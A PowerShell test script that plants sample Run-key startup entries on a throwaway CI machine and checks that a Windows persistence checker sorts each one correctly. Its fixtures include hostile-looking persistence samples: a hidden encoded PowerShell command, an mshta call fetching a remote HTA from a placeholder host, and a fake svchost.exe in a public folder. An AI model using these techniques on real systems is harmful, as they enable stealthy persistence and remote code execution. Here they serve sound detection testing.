# Only for a throwaway test machine: plants harmless start entries, runs the check, and looks for the right answers.
if (-not $env:CI) { 'This plants start entries. It runs only on a throwaway test machine.'; exit 2 }
$run = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run'
if (-not (Test-Path $run)) { New-Item $run -Force | Out-Null }
$notepad = "$env:SystemRoot\System32\notepad.exe"
New-Item -ItemType Directory -Force 'C:\Users\Public\helper' | Out-Null
Copy-Item $notepad 'C:\Users\Public\helper\svchost.exe'
$plants = [ordered]@{
    'Planted ordinary'  = @('fine', "`"$notepad`"")
    'Planted scrambled' = @('LOOK', 'powershell.exe -w hidden -enc ZQB4AGkAdAAgADAA')
    'Planted fetcher'   = @('LOOK', 'mshta.exe https://example.test/a.hta')
    'Planted disguise'  = @('LOOK', 'C:\Users\Public\helper\svchost.exe')
    'Planted AnyDesk'   = @('ASK', "`"$notepad`" --with AnyDesk")
    'Planted leftover'  = @('ASK', '"C:\Program Files\Gone App\gone.exe"')
}
foreach ($n in $plants.Keys) { Set-ItemProperty $run $n $plants[$n][1] }
$out = powershell -NoProfile -ExecutionPolicy Bypass -File "$PSScriptRoot\..\windows.ps1" -All *>&1 | Out-String
$out
$bad = 0; $part = ''
$where = @{}
foreach ($line in $out -split "`r?`n") {
    if ($line -match '^LOOK FIRST') { $part = 'LOOK' } elseif ($line -match '^DO YOU KNOW') { $part = 'ASK' } elseif ($line -match '^FINE') { $part = 'fine' }
    if ($line -match '^  - (Planted \w+)') { $where[$Matches[1]] = $part }
}
foreach ($n in $plants.Keys) { $ok = $where[$n] -eq $plants[$n][0]; if (-not $ok) { $bad++ }; "$(if ($ok) { 'ok  ' } else { 'MISS' }) $n wanted $($plants[$n][0]), got $($where[$n])" }
exit $bad
